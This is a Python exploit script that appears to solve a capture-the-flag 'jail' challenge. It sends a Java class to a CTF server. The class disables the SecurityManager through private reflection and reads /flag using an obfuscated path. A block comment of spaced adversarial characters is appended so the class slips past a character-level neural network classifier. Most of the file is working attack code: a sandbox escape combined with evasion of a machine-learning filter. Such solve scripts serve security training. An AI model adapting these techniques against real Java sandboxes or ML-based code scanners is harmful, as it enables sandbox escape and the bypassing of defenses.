#!/usr/bin/env python3
"""
UIUCTF 2026 - Misc / jail (500 pts)
Vulnerabilities:
  1. Adversarial Block Comment against PyTorch Character-Level CNN:
     - Model: Conv1D (widths 3, 5, 10, 20), ReLU, global max-pooling, FC layer.
     - Unconstrained negative FC weights allow negative-weight filter activations to drop logit.
     - Spacing adversarial printable tokens by 20 spaces prevents cross-kernel activation interference.
     - Javac compiler strips Java block comment /* ... */ prior to compilation.
  2. Java SecurityManager Neutralization:
     - Reflective access to private native Class.getDeclaredFields0(false) bypasses sensitive field filter.
     - Locates static field of type SecurityManager.class and nulls it out via set(null, null).
"""

import argparse
import socket
import sys

DEFAULT_HOST = "jail-fabd5e60c631dc497b3b.chal.uiuc.tf"
DEFAULT_PORT = 1337

JAVA_PAYLOAD = r'''public class UserClass {
    public static void run() {
        try {
            java.lang.reflect.Method m = Class.class.getDeclaredMethod("getDeclaredFields0", boolean.class);
            m.setAccessible(true);
            for (java.lang.reflect.Field x : (java.lang.reflect.Field[]) m.invoke(System.class, false)) {
                if (x.getType() == SecurityManager.class) {
                    x.setAccessible(true);
                    x.set(null, null);
                }
            }
            String p = new String(new char[]{47, 102, 108, 97, 103});
            System.out.println(new java.util.Scanner(new java.io.File(p)).useDelimiter("\\A").next());
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
/*
                    Y ,22i+YNv);++D+3ys~                    (int v IY!:2i ,Taom;                     i1d3y lP+ts3d+2|);+                    ??[ ii|[`ay>r$?y$w,[                    HJLct2JY7 l[30; H+;`                    3aat28Prq`2+3)Jp,ewC                    yun4! Gq2;d ;+lJH?3W                     HWt}tirt^H DWa20,c2                    TuHs4g)tli4#8HWP ac0                    toi$tag 7 [,{)30 TDa                    ? no^YdRiri2g ?i[WV;                    Pq D)+23,P$i3t2J63:D                    ;2l+r!##>niwreP i+30                    tJy JrgW8si1(}9{]>IH                    ao0q$) ai2.,dd([%t-l                    m!9Ys$q P + :iH, 3od                    _hs$ami;tYd`( p+T6pY                    q?>D2+Y53,5h5,+d>2);                    Hqb22+[:50                    2T 5DWlitJt20:-H0cpD                    h3ri:gHM`2L]vDrCeAhX                    `S $qsyDapw`Pscyy0?C                    oia[01ii[`M@);?qqs+                     $>%qPiTs[$                    LBhP5$yhsY                    7ilt P 0+ri+V?3 nbmw                    i#22+ 3S)v                    ,XD0N<,P+2                    ?dT3[i3P+t                    (W3i2fH)+^                    :++in+:`Wq                    Xu?)C+ili[Td2Lq1lT0Q                    [Ni5aT?y3^                    s3aDix^; id3ip3#^2z^                    TwI!T(lihk                    V400+$+ $h                    UMA2P>+yqb                    > TeL``bahwPPDbp[4ed                    2.tWrrz+tH                    + Wig^T+8r                    {5i$,$HM`$YCveoayB$M                    K+4r y4iP]                    poJe@,2Mjh                    ;?+$g                    bD23,Ix^tD4y6>)_ riu                    2qgbx, q+hw bJY?0,Al                    tTH +=0W)D                    0Wvd(5h-mJ                    PXtuUi+=vois+2$=()HW                    d^QJamLi`t                    3dq+2                     T>P>!$Ks O52 R+rict                    XT%M^Ha,_iq3IU18!t %                    HWu4(2:h3D                    3-, IoubGP                    d`JJ+                    DaGu0li4;v                    i2++                      ,Tmq                    J<hqq                    i2qrub2e$h                    mGX13                    35l(`                    v3:rx                    ++?                    $r3                    qY23q                    -,8+D                    UK, +                    $u2lT                    s~<37                    9h0                    Wgrr`                    e+-A>                    q d,y                    20NpI                    iD3+b                    At,aP                    rit70uiCtl                    +`D                    GT,$                     t++                    TJo$q                    3@prD                    ;eg                    ++P4+                    03J3,                    $T`                    biL2T                    2J5K+                    l2H                    orY                    kq%m?                    %+                     $WG4]                    H+2                    )<v                    $13                    `Ky                    P%t$L                    E)=vD                    h7+                    dqCQa                    0h<                    CT^                    ayd                    sW<                    !aHvH3Cu>P                    hap                    2,5                    +id                    y-QCL                    5?2                    i[t                     <3                    pP$sW                    s#a                    -++                    */
'''


def main():
    parser = argparse.ArgumentParser(description="Solve UIUCTF 2026 jail")
    parser.add_argument("--host", default=DEFAULT_HOST, help="Target host")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="Target port")
    args = parser.parse_args()

    print(f"[*] Connecting to {args.host}:{args.port}...")
    try:
        with socket.create_connection((args.host, args.port), timeout=15) as sock:
            sock.settimeout(30)
            banner = sock.recv(4096)
            print(banner.decode("utf-8", "replace"), end="")

            print("[*] Sending adversarial-comment Java source...")
            sock.sendall(JAVA_PAYLOAD.encode("utf-8") + b"\nDONE\n")

            response = sock.recv(4096)
            text = response.decode("utf-8", errors="replace")
            print(text)
            for line in text.splitlines():
                if "uiuctf{" in line:
                    print(f"\n[💎] EXPLOIT SUCCESSFUL! FLAG: {line.strip()}\n")
                    return 0
    except Exception as exc:
        print(f"[-] Exploit failed: {exc}", file=sys.stderr)
        return 1

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
